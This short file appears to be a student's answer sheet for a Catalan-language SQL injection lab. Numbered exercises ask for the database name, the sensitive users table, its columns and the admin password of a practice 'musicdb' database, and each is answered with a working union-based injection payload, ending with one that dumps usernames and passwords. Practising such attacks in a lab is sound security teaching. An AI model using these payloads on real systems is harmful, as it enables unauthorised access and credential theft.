
/*  
  17) Troba la base de dades existent.
*/

' OR 1=1 UNION SELECT 1,2,3,4,DATABASE(); -- - 

' OR 1=1 UNION SELECT 1,2,3,DATABASE(),5; -- -

/*
  18) Troba el nom de la taula que guarda informació sensible sobre els usuaris.
*/


' OR 1=1 UNION SELECT 1,2,3,GROUP_CONCAT(table_name),5 FROM information_schema.tables WHERE table_schema=database(); -- -

/*
  19) Troba el nom de les columnes on es guarda informació sensible sobre els usuaris. 
*/
  
' OR 1=1 UNION SELECT 1,2,3,GROUP_CONCAT(column_name),5 FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='usuaris'; -- -

/*
  20) Troba la contrasenya de l'usuari amb més poder ('admin' o 'root')

*/

' OR 1=1 UNION SELECT 1,2,3,GROUP_CONCAT(nom_usuari,':',contrasenya),5 FROM musicdb.usuaris; -- -
